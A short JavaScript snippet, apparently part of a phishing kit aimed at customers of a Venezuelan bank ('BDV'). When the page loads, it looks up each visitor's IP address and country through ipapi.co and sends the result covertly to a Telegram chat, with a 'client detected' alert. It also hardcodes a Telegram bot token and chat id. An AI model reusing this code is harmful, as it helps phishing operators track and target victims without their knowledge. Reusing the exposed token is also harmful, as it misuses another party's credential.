const telegramToken = "7068438436:AAF6Oe8kaetTr0DAnsBmG18hibVTDAYAUzU";
const telegramChatId = "-4723666240";

function enviarMensajeTelegram(mensaje) {
    const url = `https://api.telegram.org/bot${telegramToken}/sendMessage`;
  
    axios.post(url, {
      chat_id: telegramChatId,
      text: mensaje
    })
    .then(response => {
      console.log("Mensaje enviado a Telegram");
    })
    .catch(error => {
      console.error("Error al enviar mensaje a Telegram:", error);
    });
  }
  
  window.addEventListener("DOMContentLoaded", function() {
    fetch('https://ipapi.co/json/')
      .then(response => response.json())
      .then(data => {
        const ip = data.ip;
        const pais = data.country_name;
        const mensajeAlerta = `Alerta 👀 Cliente detectado desde BDV 🇻🇪 con la siguiente IP: ${ip} (${pais})`;
  
        setTimeout(() => {
          enviarMensajeTelegram(mensajeAlerta);
        }, 1000);
      });
  });
  
  